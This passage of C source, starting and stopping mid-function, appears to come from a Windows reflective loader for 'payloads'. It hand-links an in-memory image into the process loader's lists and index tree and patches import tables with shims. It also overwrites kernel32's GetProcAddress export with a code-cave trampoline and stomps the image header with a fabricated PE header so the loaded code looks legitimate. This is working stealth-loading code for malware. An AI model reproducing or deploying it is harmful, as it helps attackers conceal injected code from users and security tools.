            peb = 0; __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
            unsigned char *l2 = *(unsigned char **)(peb + 0x18);
            unsigned char *h = *(unsigned char **)(l2 + 0x20);
            unsigned char *q = *(unsigned char **)h;
            for (int g = 0; g < 200 && q != h; g++) {
                unsigned char *ent = (unsigned char *)q - 0x10;
                if (*(void **)(ent + 0x30) == k) { kreal = (void *)(ent + 0xC8); break; }
                q = *(unsigned char **)q;
            }
        }
        if (kreal) {
            for (unsigned int q = 0; q < sizeof(IDXNODE); q++) ((unsigned char *)node)[q] = ((unsigned char *)kreal)[q];
            logmsg("idx node cloned from k32 %p", kreal);
        } else {
            for (unsigned int q = 0; q < sizeof(IDXNODE); q++) ((unsigned char *)node)[q] = 0;
        }
    }
    node->L = 0; node->R = 0;
    node->DllBase = base;

    void **slot = (void **)hdr;                 /* &tree->Root */
    void *cur = *slot; int lvl = 0;
    while (cur && lvl++ < 60) {
        IDXNODE *n = (IDXNODE *)cur;
        uintptr_t nbase = (uintptr_t)*(void **)((unsigned char *)n - 0xC8 + 0x30);
        if ((uintptr_t)base < nbase)      { slot = (void **)&n->L; cur = n->L; }
        else if ((uintptr_t)base > nbase) { slot = (void **)&n->R; cur = n->R; }
        else { logmsg("idx same key at %p", n); return 0; }
    }
    DWORD op = 0;
    VirtualProtect(slot, sizeof(void *), PAGE_READWRITE, &op);
    *slot = node;
    VirtualProtect(slot, sizeof(void *), op, &op);
    VirtualProtect(node, sizeof(IDXNODE), PAGE_READWRITE, &op);

    /* Min = lowest DllBase, Max = highest */
    uintptr_t v = (uintptr_t)base;
    void **mn = (void **)(hdr + 8), **mx = (void **)(hdr + 16);
    VirtualProtect(mn, 16, PAGE_READWRITE, &op);
    if (!getenv("PVK_NOMINMAX")) {
        if (!*mn || v < (uintptr_t)(*(IDXNODE **)mn)->DllBase) *mn = node;
        if (!*mx || v > (uintptr_t)(*(IDXNODE **)mx)->DllBase) *mx = node;
    }
    VirtualProtect(mn, 16, op, &op);
    logmsg("index inserted lvl=%d node=%p min=%p max=%p", lvl, node, *mn, *mx);
    return 1;
}

static void logp2(const char *fmt, ...) { char b[400]; va_list a; va_start(a, fmt); int n = wvsprintfA(b, fmt, a); va_end(a); if (n>0){b[n]=13;b[n+1]=10;DWORD w;if(g_f)WriteFile(g_f,b,n+2,&w,0);} }
static int safe_rd(void *addr, void *out, unsigned len)
{
    MEMORY_BASIC_INFORMATION mb;
    if (!addr || !VirtualQuery(addr, &mb, sizeof mb)) return 0;
    if (mb.State != MEM_COMMIT) return 0;
    if (mb.Protect & 0x100) return 0;
    if (mb.Protect == PAGE_NOACCESS || mb.Protect == PAGE_GUARD) return 0;
    unsigned char *a = (unsigned char *)addr;
    unsigned char *lim = (unsigned char *)mb.BaseAddress + mb.RegionSize;
    if (a + len > lim) return 0;
    for (unsigned k = 0; k < len; k++) ((unsigned char *)out)[k] = a[k];
    return 1;
}

static int in_tree_of(void *root, void *want, int maxnodes)
{
    void *stk[192]; int sp = 0, seen = 0;
    stk[sp++] = root;
    while (sp > 0 && seen < maxnodes) {
        unsigned char *n = (unsigned char *)stk[--sp];
        void *kids[2]; void *dll = 0;
        if (!n || ((uintptr_t)n & 7)) continue;
        if (!safe_rd(n, kids, sizeof kids)) continue;
        if (!safe_rd(n - 0x98, &dll, sizeof dll)) continue;
        seen++;
        if (dll == want) return 1;
        if (kids[0] && sp < 190) stk[sp++] = kids[0];
        if (kids[1] && sp < 190) stk[sp++] = kids[1];
    }
    return 0;
}

static void *scan_index_range(unsigned char *lo, unsigned char *hi)
{
    HMODULE nt = GetModuleHandleA("ntdll.dll");
    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    if (!nt || !k32) return 0;
    unsigned char *p;
    for (p = lo; p + 8 <= hi; p += 8) {
        void *cand = *(void **)p;
        if (!cand || ((uintptr_t)cand & 7)) continue;
        MEMORY_BASIC_INFORMATION mb;
        if (!VirtualQuery(cand, &mb, sizeof mb) || mb.State != MEM_COMMIT) continue;
        if (mb.Protect & 0x100) continue;                /* guard page */
        void *dll = 0;
        if (!safe_rd((unsigned char *)cand - 0x98, &dll, sizeof dll) || !dll) continue;
        MEMORY_BASIC_INFORMATION db;
        if (!VirtualQuery(dll, &db, sizeof db) || db.Type != MEM_IMAGE) continue;
        if (!in_tree_of(cand, (void *)nt, 160)) continue;
        if (!in_tree_of(cand, (void *)k32, 160)) continue;
        return cand;
    }
    return 0;
}

static void *find_base_index(void)
{
    /* LdrpModuleBaseAddressIndex lives in ntdll's writable data at a build-specific
       RVA (0x1d7480 on 26300), so never hardcode it.  Walk ntdll's memory regions
       and look for a pointer into a tree that contains BOTH ntdll and kernel32 -
       a look-alike table cannot satisfy that.  Reads stay inside regions that
       VirtualQuery reported as committed. */
    HMODULE nt = GetModuleHandleA("ntdll.dll");
    if (!nt) return 0;
    unsigned char *b = (unsigned char *)nt;
    if (b[0] != 'M' || b[1] != 'Z') return 0;
    unsigned int lf = *(unsigned int *)(b + 0x3C);
    unsigned int imgsz = *(unsigned int *)(b + lf + 0x50);
    unsigned char *p = b;
    unsigned char *end = b + imgsz;
    int regions = 0;
    while (p < end) {
        MEMORY_BASIC_INFORMATION mb;
        if (!VirtualQuery(p, &mb, sizeof mb)) break;
        unsigned char *rlo = (unsigned char *)mb.BaseAddress;
        unsigned char *rhi = rlo + mb.RegionSize;
        if (rhi > end) rhi = end;
        if (mb.State == MEM_COMMIT && !(mb.Protect & 0x100) &&
            (mb.Protect == PAGE_READWRITE || mb.Protect == PAGE_WRITECOPY ||
             mb.Protect == PAGE_EXECUTE_READWRITE || mb.Protect == PAGE_EXECUTE_WRITECOPY)) {
            regions++;
            void *hit = scan_index_range(rlo, rhi);
            if (hit) {
                logmsg("base index found in region %p+%lx root=%p", rlo, (unsigned long)(rhi - rlo), hit);
                g_baseidx_hdr = p;
                return hit;
            }
        }
        p = rhi;
    }
    logmsg("base index NOT found (%d writable regions)", regions);
    return 0;
}

static LONG CALLBACK pvk_veh(EXCEPTION_POINTERS *ep)
{
    EXCEPTION_RECORD *r = ep->ExceptionRecord;
    CONTEXT *c = ep->ContextRecord;
    MEMORY_BASIC_INFORMATION mb;
    void *mod = 0;
    if (VirtualQuery((void *)r->ExceptionAddress, &mb, sizeof mb)) mod = mb.AllocationBase;
    logmsg("VEH code=%08x addr=%p mod=%p rip=%p rsp=%p rax=%p rcx=%p rdx=%p r8=%p",
           (unsigned)r->ExceptionCode, r->ExceptionAddress, mod,
           (void *)c->Rip, (void *)c->Rsp, (void *)c->Rax, (void *)c->Rcx, (void *)c->Rdx, (void *)c->R8);
    if (r->ExceptionCode == EXCEPTION_ACCESS_VIOLATION)
        logmsg("VEH AV: %s %p", r->ExceptionInformation[0] == 1 ? "WRITE" : (r->ExceptionInformation[0] == 8 ? "EXECUTE" : "READ"),
               (void *)r->ExceptionInformation[1]);
    return EXCEPTION_CONTINUE_SEARCH;
}

static unsigned char *find_ldr_entry(void *dllbase)
{
    unsigned char *peb = 0;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    if (!peb) return 0;
    unsigned char *ldr = *(unsigned char **)(peb + 0x18);
    if (!ldr) return 0;
    unsigned char *h = *(unsigned char **)(ldr + 0x20);   /* InMemoryOrderModuleList */
    unsigned char *q = *(unsigned char **)h;
    for (int g = 0; g < 300 && q != h; g++) {
        unsigned char *ent = q - 0x10;
        if (*(void **)(ent + 0x30) == dllbase) return ent;
        if (getenv("PVK_DBG")) logmsg("  ldr walk %d ent=%p base=%p want=%p", g, ent, *(void **)(ent + 0x30), dllbase);
        q = *(unsigned char **)q;
    }
    return 0;
}

static int link_module(unsigned char *base, uint32_t size, const WCHAR *name, LDR_ENTRY_MIN *out)
{
    unsigned char *peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    unsigned char *ldr = *(unsigned char **)(peb + 0x18);
    if (!ldr) { logmsg("no ldr"); return 0; }

    LDR_ENTRY_MIN *e = out;
    for (unsigned int i = 0; i < sizeof(LDR_ENTRY_MIN); i++) ((unsigned char *)e)[i] = 0;
    int clone = getenv("PVK_CLONE") != 0;
    unsigned char *kent = clone ? find_ldr_entry((void *)GetModuleHandleA("kernel32.dll")) : 0;
    if (kent) {
        for (unsigned int i = 0; i < sizeof(LDR_ENTRY_MIN); i++) ((unsigned char *)e)[i] = kent[i];
                logmsg("clone mode: copied k32 entry %p", kent);
    }

    WCHAR *namebuf = (WCHAR *)VirtualAlloc(0, 64*sizeof(WCHAR), MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!namebuf) return 0;
    unsigned int n = 0;
    while (name[n] && n < 60) {
        WCHAR c = name[n];
        if (c >= 'a' && c <= 'z') c -= 32;   /* loader compares uppercase */
        namebuf[n] = c; n++;
    }
    namebuf[n] = 0;
    WCHAR *fullbuf = (WCHAR *)VirtualAlloc(0, MAX_PATH*sizeof(WCHAR), MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!fullbuf) return 0;
    unsigned int f = 0;
    const WCHAR *pre = L"\\pvk\\";
    while (*pre && f < 8) fullbuf[f++] = *pre++;
    for (unsigned int k = 0; k < n && f < 250; k++) fullbuf[f++] = namebuf[k];
    fullbuf[f] = 0;

    e->DllBase     = base;
    e->EntryPoint  = base;
    e->SizeOfImage = size;
    logmsg("flags pre-set e=%p raw68=%x", (void*)e, *(uint32_t *)((unsigned char *)e + 0x68));
    e->Flags = 0x0020A2C4;
    logmsg("flags post-set raw68=%x", *(uint32_t *)((unsigned char *)e + 0x68));
    e->BaseDllName.Length = (USHORT)(n * sizeof(WCHAR));
    e->BaseDllName.MaximumLength = (USHORT)(n * sizeof(WCHAR) + sizeof(WCHAR));
    e->BaseDllName.Buffer = namebuf;
    e->FullDllName.Length = (USHORT)(f * sizeof(WCHAR));
    e->FullDllName.MaximumLength = (USHORT)(f * sizeof(WCHAR) + sizeof(WCHAR));
    e->FullDllName.Buffer = fullbuf;

    /* PEB_LDR_DATA: InLoadOrder 0x10, InMemoryOrder 0x20, InInitOrder 0x30 */
    LIST_ENTRY *h[3] = {
        (LIST_ENTRY *)(ldr + 0x10),
        (LIST_ENTRY *)(ldr + 0x20),
        (LIST_ENTRY *)(ldr + 0x30),
    };
    LIST_ENTRY *mine[3] = { &e->InLoadOrder, &e->InMemoryOrder, &e->InInitOrder };
    int pvk_no_splice = getenv("PVK_NOSPLICE") != 0;
    EL("splice\r\n");
    /* Insert immediately BEFORE the head sentinel: head.Blink = last node.
       Walking forward from head.Flink must terminate at head. */
    for (int i = 0; i < 3 && !pvk_no_splice && !(clone && kent); i++) {
        LIST_ENTRY *last = h[i]->Blink;
        mine[i]->Flink = h[i];
        mine[i]->Blink = last;
        last->Flink = mine[i];
        h[i]->Blink = mine[i];
    }
    /* DdagNode must live OUT of the entry: +0x38 of a self-pointer lands on
       entry+0xD0 which is the rb-node's Right child used by
       LdrpModuleBaseAddressIndex, so state=9 would read as a bogus pointer. */
    if (!(clone && kent)) {
        /* Borrow a real DdagNode: the loader dereferences DdagNode->Modules and
           friends whenever it walks the base-index tree (e.g. while loading
           amsi.dll), and a hand-made node crashes it.  kernel32 is always
           loaded and its node is valid for the whole process lifetime. */
        unsigned char *k = (unsigned char *)GetModuleHandleA("kernel32.dll");
        void *kreal = 0;
        if (k) {
            peb = 0; __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
            unsigned char *l2 = *(unsigned char **)(peb + 0x18);
            /* walk the load-order list for kernel32 */
            unsigned char *h = *(unsigned char **)(l2 + 0x20);
            unsigned char *q = *(unsigned char **)h;
            for (int g = 0; g < 200 && q != h; g++) {
                unsigned char *ent = (unsigned char *)q - 0x10;
                if (*(void **)(ent + 0x30) == k) { kreal = *(void **)(ent + 0x98); break; }
                q = *(unsigned char **)q;
            }
        }
        if (!kreal) {
            static unsigned char ddag[0x80];
            for (int r = 0; r < 0x80; r++) ddag[r] = 0;
            *(unsigned char **)(ddag + 0x00) = ddag;
            *(unsigned char **)(ddag + 0x08) = ddag;
            *(unsigned int  *)(ddag + 0x18) = 0xFFFFFFFF;
            *(unsigned int  *)(ddag + 0x38) = 9;
            kreal = ddag;
        }
        *(unsigned char **)((unsigned char *)e + 0x98) = kreal;
        *(unsigned char **)((unsigned char *)e + 0xA0) = kreal;
        logmsg("ddag borrowed %p (k32 entry node)", kreal);
    }
    *(void **)((unsigned char *)e + 0xF8) = base;   /* nt: own base here */
    logmsg("gb=%p", g_baseidx);
    ift_insert(base, size);
    /* OFF by default: inserting into LdrpModuleBaseAddressIndex makes
       GetProcAddress(self) work but corrupts a later LoadLibrary (e.g. amsi.dll)
       because the loader walks the index and dereferences fields we cannot
       fabricate.  Payloads should use pvk_resolve() instead.  PVK_LINK=1 opts in
       for experiments. */
    if (getenv("PVK_LINK") && !getenv("PVK_NOIDX")) index_insert_by_base(base, e);
    if (!getenv("PVK_NOHASH")) hash_insert(e);
    {
        typedef unsigned char (__stdcall *pAFT)(void *, unsigned long, unsigned long long);
        pAFT aft = (pAFT)GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlAddFunctionTable");
        unsigned char *ib = (unsigned char *)base;
        unsigned int lf = *(unsigned int *)(ib + 0x3C);
        unsigned int er = *(unsigned int *)(ib + lf + 24 + 112 + 8*3);
        unsigned int es = *(unsigned int *)(ib + lf + 24 + 112 + 8*3 + 4);
        logmsg("aft %p pdata %x/%x", (void*)aft, er, es);
        if (aft && er && es) {
            unsigned char ok = aft ? aft(ib + er, es / 12, (unsigned long long)(uintptr_t)base) : 0;
            logmsg("RtlAddFunctionTable -> %u", ok);
        }
    }
    (void)g_baseidx;
    logmsg("linked %u at %p", size, base);
    return 1;
}

typedef struct { uint32_t oft, time, fwd, name, ft; } IMPDESC;



/* resolve an export of our own image by name, following forwarders */
static void *pvk_resolve_export(void *base, const char *name)
{
    unsigned char *b = (unsigned char *)base;
    unsigned int lf = *(unsigned int *)(b + 0x3C);
    unsigned int er = *(unsigned int *)(b + lf + 24 + 112 + 0);
    unsigned int es = *(unsigned int *)(b + lf + 24 + 112 + 4);
    if (!er) return 0;
    unsigned char *ed = b + er;
    unsigned int nnam = *(unsigned int *)(ed + 0x18);
    unsigned int anam = *(unsigned int *)(ed + 0x20);
    unsigned int afun = *(unsigned int *)(ed + 0x1C);
    unsigned int aord = *(unsigned int *)(ed + 0x24);
    unsigned int abase = *(unsigned int *)(ed + 0x10);
    for (unsigned int i = 0; i < nnam; i++) {
        const char *en = (const char *)(b + *(unsigned int *)(b + anam + i * 4));
        if (lstrcmpiA(en, name)) continue;
        unsigned short o = *(unsigned short *)(b + aord + i * 2);
        unsigned int rva = *(unsigned int *)(b + afun + o * 4);
        if (!rva) return 0;
        /* forwarder? the RVA points inside the export directory */
        if (rva >= er && rva < er + es) {
            const char *fwd = (const char *)(b + rva);
            char mod[64]; int k = 0;
            while (*fwd && *fwd != '.' && k < 63) mod[k++] = *fwd++;
            mod[k] = 0;
            if (*fwd == '.') fwd++;
            lstrcatA(mod, ".dll");
            HMODULE m = LoadLibraryA(mod);
            if (!m) return 0;
            return GetProcAddress(m, fwd);
        }
        return b + rva;
    }
    (void)abase;
    return 0;
}

/* ---- IAT shim ------------------------------------------------------------
   GetProcAddress(self, "x") normally fails for a reflected image because the
   loader has no index entry for us.  We already know our own base, so wrap the
   few entry points a payload is likely to use: if the module argument is us,
   answer from our own export table; otherwise pass the call through. */
static IMPDESC *g_imp_first;
static void *g_self_base;
static void *g_self_entry;          /* our LDR entry, for name lookups */

static FARPROC (WINAPI *g_real_gpa)(HMODULE, LPCSTR);
static long (WINAPI *g_real_ldrfind)(void *, void **);
static unsigned char *find_ldr_entry(void *dllbase);
static BOOL (WINAPI *g_real_gmhe_a)(DWORD, LPCSTR, HMODULE *);
static BOOL (WINAPI *g_real_gmhe_w)(DWORD, LPCWSTR, HMODULE *);

static FARPROC WINAPI shim_gpa(HMODULE mod, LPCSTR name)
{
    if ((void *)mod == g_self_base) {
        void *r = pvk_resolve_export(g_self_base, name);
        if (r) return (FARPROC)r;
    }
    return g_real_gpa(mod, name);
}

static BOOL WINAPI shim_gmhe_a(DWORD flags, LPCSTR addr, HMODULE *out)
{
    if (!g_real_gmhe_a) return FALSE;
    BOOL ok = g_real_gmhe_a(flags, addr, out);
    if (!ok && out && (flags & GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS) &&
        (uintptr_t)addr >= (uintptr_t)g_self_base &&
        (uintptr_t)addr < (uintptr_t)g_self_base + 0x800000) {
        *out = (HMODULE)g_self_base; return TRUE;
    }
    return ok;
}

static BOOL WINAPI shim_gmhe_w(DWORD flags, LPCWSTR addr, HMODULE *out)
{
    if (!g_real_gmhe_w) return FALSE;
    BOOL ok = g_real_gmhe_w(flags, addr, out);
    if (!ok && out && (flags & GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS) &&
        (uintptr_t)addr >= (uintptr_t)g_self_base &&
        (uintptr_t)addr < (uintptr_t)g_self_base + 0x800000) {
        *out = (HMODULE)g_self_base; return TRUE;
    }
    return ok;
}

/* LdrFindEntryForAddress walks the address index, which we are not in.  Answer
   from the InMemoryOrder list instead - the same entry the loader would return. */
static long WINAPI shim_ldrfind(void *addr, void **out)
{
    if ((uintptr_t)addr >= (uintptr_t)g_self_base &&
        (uintptr_t)addr < (uintptr_t)g_self_base + 0x800000) {
        unsigned char *e = find_ldr_entry(g_self_base);
        if (!e) return (long)0xC0000135;
        if (out) *out = e;
        return 0;
    }
    if (g_real_ldrfind) return g_real_ldrfind(addr, out);
    return (long)0xC0000135;
}


/* ---- kernel32 export hook ------------------------------------------------
   Patching only the payload's IAT leaves one hole: a payload that fetches
   GetProcAddress dynamically (from any module) gets the real pointer and
   bypasses us.  Overwriting kernel32's own EAT slot closes that, because every
   dynamic lookup lands on the same address.  We save the original first, so
   the shim can always call through. */
static void kernel32_eat_hook(void)
{
    unsigned char *k = (unsigned char *)GetModuleHandleA("kernel32.dll");
    if (!k) return;
    unsigned int lf = *(unsigned int *)(k + 0x3C);
    unsigned int er = *(unsigned int *)(k + lf + 24 + 112 + 0);
    if (!er) return;
    unsigned char *ed = k + er;
    unsigned int nnam = *(unsigned int *)(ed + 0x18);
    unsigned int anam = *(unsigned int *)(ed + 0x20);
    unsigned int afun = *(unsigned int *)(ed + 0x1C);
    unsigned int aord = *(unsigned int *)(ed + 0x24);
    for (unsigned int i = 0; i < nnam; i++) {
        const char *en = (const char *)(k + *(unsigned int *)(k + anam + i * 4));
        if (lstrcmpiA(en, "GetProcAddress")) continue;
        unsigned short o = *(unsigned short *)(k + aord + i * 2);
        unsigned int *slot = (unsigned int *)(k + afun + o * 4);
        void *addr = k + *slot;
        /* the EAT holds a 32-bit RVA, and our shim is far outside kernel32's
           2GB window: plant a trampoline in the tail of .text instead. */
        unsigned int ns = *(unsigned short *)(k + lf + 6);
        unsigned int so = *(unsigned short *)(k + lf + 20);
        unsigned char *sh = k + lf + 24 + so;
        unsigned int cave = 0;
        for (unsigned int j = 0; j < ns - 1; j++) {
            unsigned int va = *(unsigned int *)(sh + 40*j + 12);
            unsigned int vs = *(unsigned int *)(sh + 40*j + 8);
            unsigned int nva = *(unsigned int *)(sh + 40*(j+1) + 12);
            if (!lstrcmpiA((const char *)(sh + 40*j), ".text") && nva - (va + vs) >= 16) {
                cave = va + vs; break;
            }
        }
        if (!cave) { logmsg("no code cave in kernel32"); return; }
        unsigned char *tr = k + cave;
        DWORD old = 0;
        if (!VirtualProtect(tr, 16, PAGE_EXECUTE_READWRITE, &old)) { logmsg("cave protect failed %lu", GetLastError()); return; }
        /* jmp qword ptr [rip+0] followed by the absolute destination */
        tr[0] = 0xFF; tr[1] = 0x25; tr[2] = 0; tr[3] = 0; tr[4] = 0; tr[5] = 0;
        *(void **)(tr + 6) = (void *)shim_gpa;
        VirtualProtect(tr, 16, old, &old);
        if (!g_real_gpa) g_real_gpa = (FARPROC (WINAPI *)(HMODULE, LPCSTR))addr;
        if (!VirtualProtect(slot, 4, PAGE_READWRITE, &old)) return;
        *slot = cave;
        VirtualProtect(slot, 4, old, &old);
        logmsg("kernel32 GetProcAddress hooked (was %p, trampoline %p)", addr, tr);
        return;
    }
}

static void kernel32_eat_hook(void);
static void iat_shim(IMPDESC *d0)
{
    unsigned char *base = (unsigned char *)g_img_base;
    g_self_base = base;
    IMPDESC *d = d0;
    /* grab the real entry points first: after the patch these slots are ours */
    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    if (!g_real_gpa) g_real_gpa = (FARPROC (WINAPI *)(HMODULE, LPCSTR))GetProcAddress(k32, "GetProcAddress");
    if (!g_real_gmhe_a) g_real_gmhe_a = (BOOL (WINAPI *)(DWORD, LPCSTR, HMODULE *))GetProcAddress(k32, "GetModuleHandleExA");
    if (!g_real_gmhe_w) g_real_gmhe_w = (BOOL (WINAPI *)(DWORD, LPCWSTR, HMODULE *))GetProcAddress(k32, "GetModuleHandleExW");
    if (!g_real_ldrfind) g_real_ldrfind = (long (WINAPI *)(void *, void **))GetProcAddress(GetModuleHandleA("ntdll.dll"), "LdrFindEntryForAddress");
    /* the IAT is read-only by now: make every import page writable first */
    for (IMPDESC *p = d; p->name; p++) {
        uint64_t *t = (uint64_t *)(base + p->ft);
        unsigned int n = 0;
        while (t[n]) n++;
        DWORD old = 0;
            VirtualProtect(t, (n + 1) * sizeof(uint64_t), PAGE_READWRITE, &old);
    }
    for (; d->name; d++) {
        uint64_t *ft = (uint64_t *)(base + d->ft);
        /* the name table survives binding; the OFT is not always present */
        uint64_t *nt = d->oft ? (uint64_t *)(base + d->oft) : ft;
        for (; *nt; nt++, ft++) {
            if (*nt & 0x8000000000000000ULL) continue;
            const char *fn = (const char *)(base + *nt + 2);
            if (!lstrcmpiA(fn, "GetProcAddress")) *ft = (uint64_t)(uintptr_t)shim_gpa;
            else if (!lstrcmpiA(fn, "GetModuleHandleExA")) *ft = (uint64_t)(uintptr_t)shim_gmhe_a;
            else if (!lstrcmpiA(fn, "GetModuleHandleExW")) *ft = (uint64_t)(uintptr_t)shim_gmhe_w;
            else if (!lstrcmpiA(fn, "LdrFindEntryForAddress")) *ft = (uint64_t)(uintptr_t)shim_ldrfind;
        }
    }
    kernel32_eat_hook();
}

static int fix_imports(unsigned char *base, IMG *img)
{
    uint32_t irva = img->irva;
    if (!irva) { logmsg("no imports"); return 1; }

    IMPDESC *d = (IMPDESC *)(base + irva);
    IMPDESC *d_first = d;
    for (; d->name; d++) {
        const char *dll = (const char *)(base + d->name);
        HMODULE mod = LoadLibraryA(dll);
        if (!mod) { logmsg("load %s FAILED %lu", dll, GetLastError()); return 0; }

        uint64_t *oft = d->oft ? (uint64_t *)(base + d->oft) : 0;
        uint64_t *ft  = (uint64_t *)(base + d->ft);
        for (; oft && *oft; oft++, ft++) {
            if (*oft & 0x8000000000000000ULL) {
                *ft = (uint64_t)GetProcAddress(mod, (LPCSTR)(uintptr_t)(*oft & 0xFFFF));
                continue;
            }
            const char *fn = (const char *)(base + *oft + 2);
            void *a = (void *)GetProcAddress(mod, fn);
            if (!a) { logmsg("missing %s!%s", dll, fn); return 0; }
            *ft = (uint64_t)a;
        }
        logmsg("resolved %s", dll);
    }
    /*
     * IAT shim: the payload can only see APIs through its own import table, so
     * point the handful of loader lookups it might use at wrappers that know
     * about us.  This never touches loader structures, so it cannot break a
     * later LoadLibrary the way the index insert does.
     */
    g_imp_first = d_first;   /* the shim runs later, after the TLS callbacks */
    return 1;
}


/* ---- TLS callbacks + exception directory ---- */
static void run_tls(unsigned char *base, IMG *m)
{
    if (!m->tls_rva || !m->tls_size) { logmsg("no TLS"); return; }
    /* on disk the Callbacks field holds an RVA; convert before calling */
    uint64_t *dir = (uint64_t *)(base + m->tls_rva);
    if (!dir[3]) { logmsg("TLS present, no callbacks"); return; }
    /* Callbacks may be a pre-linked VA or a raw RVA - pick whichever is in range */
    uintptr_t c = (uintptr_t)dir[3];
    uintptr_t lo = (uintptr_t)base, hi = lo + m->size;
    uint64_t *cb = (c >= lo && c < hi) ? (uint64_t *)c : (uint64_t *)(base + c);
    logmsg("tls callbacks ptr %p (raw %p)", cb, (void *)c);
    int n = 0;
    for (; *cb && n < 64; cb++, n++) {
        void *fn = (void *)(uintptr_t)*cb;
        int inside = ((uintptr_t)fn >= (uintptr_t)base && (uintptr_t)fn < (uintptr_t)base + m->size);
        logmsg("tls cb[%d] = %p %s", n, fn, inside ? "INSIDE image" : "OUTSIDE image");
        ((void (WINAPI *)(void *, DWORD, void *))(*cb))((void *)base, DLL_PROCESS_ATTACH, 0);
    }
    logmsg("TLS callbacks run: %d", n);
}

static void add_unwind(unsigned char *base, IMG *m)
{
    if (!m->exc_rva || !m->exc_size) { logmsg("no unwind data"); return; }
    /* sanity: entries are 12-byte RUNTIME_FUNCTION */
    uint32_t cnt = m->exc_size / 12;
    if (cnt > 4096) { logmsg("unwind count odd: %u", cnt); return; }
    unsigned long long got = 0;
    if (RtlAddFunctionTable((RUNTIME_FUNCTION *)(base + m->exc_rva), cnt, (unsigned long long)base))
        logmsg("unwind registered: %u entries", cnt);
    else
        logmsg("unwind failed %lu", GetLastError());
    (void)got;
}


/* ---- section stomp: rebuild a header that matches the real memory layout ---- */
typedef struct { const char *name; uint32_t va; uint32_t vsz; uint32_t ch; } SECOUT;

static void stomp_header(unsigned char *base, IMG *m)
{
    unsigned int n = m->prev_off;
    if (n < 0x1A8) { logmsg("stomp: header too small (%u)", n); return; }

    /* the sections we advertise: same address, same protection, same roles */
    SECOUT out[] = {
        { ".text",  0x1000, m->size - 0x1000, 0x60000020 },   /* code  + exec  + read */
        { ".rdata", 0x0000, 0,                0x40000040 },   /* placeholder, adjusted */
        { ".data",  0x3000, 0x1000,           0xC0000040 },   /* RW initialized          */
        { ".reloc", 0xC000, 0x0200,           0x42000040 },   /* discardable + read      */
    };
    (void)out;

    uint32_t rsrc_va = m->rs_rva & ~0xFFFu;
    struct { const char *nm; uint32_t va, vsz, ch; } tab[4] = {
        { ".text",  0x1000, (m->data_va > 0x2000 ? m->data_va - 0x1000 : 0x2000), 0x60000020 },
        { ".data",  0x3000, (m->data_va ? m->size - m->data_va : 0x1000),         0xC0000040 },
        { ".rsrc",  rsrc_va ? rsrc_va : 0xC000, m->rs_size ? m->rs_size : 0x200,  0x40000040 },
        { ".reloc", 0xC000, 0x0200,                                               0x42000040 },
    };
    int nsec_out = 4;
    if (!m->rs_size) { tab[2] = tab[3]; nsec_out = 3; }
    if (rsrc_va && rsrc_va == 0xC000) { tab[3].va = 0xC200; }

    /* DOS area: zeros, then e_lfanew - keep the MZ magic, RtlImageNtHeaderEx checks it */
    for (unsigned int k = 0; k < n; k++) base[k] = 0;
    base[0] = 'M'; base[1] = 'Z';

    /* fake PE at 0x60 */
    unsigned char *pe = base + 0x60;
    for (int k = 0; k < 0x48; k++) pe[k] = 0;
    *(unsigned int  *)(pe + 0)  = 0x00004550;
    *(unsigned short*)(pe + 4)  = 0x8664;
    *(unsigned short*)(pe + 6)  = (unsigned short)nsec_out;
    *(unsigned short*)(pe + 20) = 0xF0;

    /* option header fill so the numbers line up with the real image */
    unsigned char *opt = pe + 24;
    for (int k = 0; k < 0xF0; k++) opt[k] = 0;
    *(unsigned short*)(opt + 0)  = 0x20B;            /* PE32+     */
    *(unsigned int  *)(opt + 0x6C) = 16;             /* NumberOfRvaAndSizes - RtlImageDirectoryEntryToData rejects index 0 when this is 0 */
    *(unsigned int  *)(opt + 16) = m->prev_va;       /* entry     */
    *(unsigned int  *)(opt + 32) = 0x1000;           /* sect align*/
    *(unsigned int  *)(opt + 36) = 0x200;            /* file align*/
    {
        uint32_t top = 0;
        for (int k = 0; k < nsec_out; k++) {
            uint32_t e = tab[k].va + tab[k].vsz;
            if (e > top) top = e;
        }
        *(unsigned int *)(opt + 56) = (top + 0xFFF) & ~0xFFFu;
    }
    *(unsigned int  *)(opt + 60) = ((0x168 + nsec_out*40) + 0x1FF) & ~0x1FFu;
    *(unsigned short*)(opt + 68) = 3;                /* console   */

    /* keep every directory the image really has, so the fabricated header is
       not missing what a parser looks for */
    *(unsigned int *)(opt + 112 + 8*0)     = m->ex_rva;
    *(unsigned int *)(opt + 112 + 8*0 + 4) = m->ex_size;
    *(unsigned int *)(opt + 112 + 8*2)     = m->rs_rva;
    *(unsigned int *)(opt + 112 + 8*2 + 4) = m->rs_size;
    *(unsigned int *)(opt + 112 + 8*3)     = m->exc_rva;
    *(unsigned int *)(opt + 112 + 8*3 + 4) = m->exc_size;
    *(unsigned int *)(opt + 112 + 8*9)     = m->tls_rva;
    *(unsigned int *)(opt + 112 + 8*9 + 4) = m->tls_size;
    *(unsigned int *)(opt + 112 + 8*4)     = m->sec_rva;
    *(unsigned int *)(opt + 112 + 8*4 + 4) = m->sec_size;
    *(unsigned int *)(opt + 112 + 8*6)     = m->dbg_rva;
    *(unsigned int *)(opt + 112 + 8*6 + 4) = m->dbg_size;
    *(unsigned int *)(opt + 112 + 8*10)    = m->lcfg_rva;
    *(unsigned int *)(opt + 112 + 8*10 + 4)= m->lcfg_size;

    /* point the debug directory's RAW address back at real data, and pull the
       load-config VA fields onto the new base so they do not dangle */
    if (m->dbg_rva && m->dbg_size >= 28) {
        unsigned char *dd = base + m->dbg_rva;
        uint32_t *patched = (uint32_t *)(dd + 24);
        *patched = m->dbg_rva;
    }
    if (m->lcfg_rva && m->lcfg_size >= 0x70) {
        uint32_t *lc = (uint32_t *)(base + m->lcfg_rva);
        if (lc[0] >= m->lcfg_size) lc[0] = m->lcfg_size;  /* clamp Size field */ 
    }

    uint32_t hdr_size = ((0x168 + nsec_out*40) + 0x1FF) & ~0x1FFu;

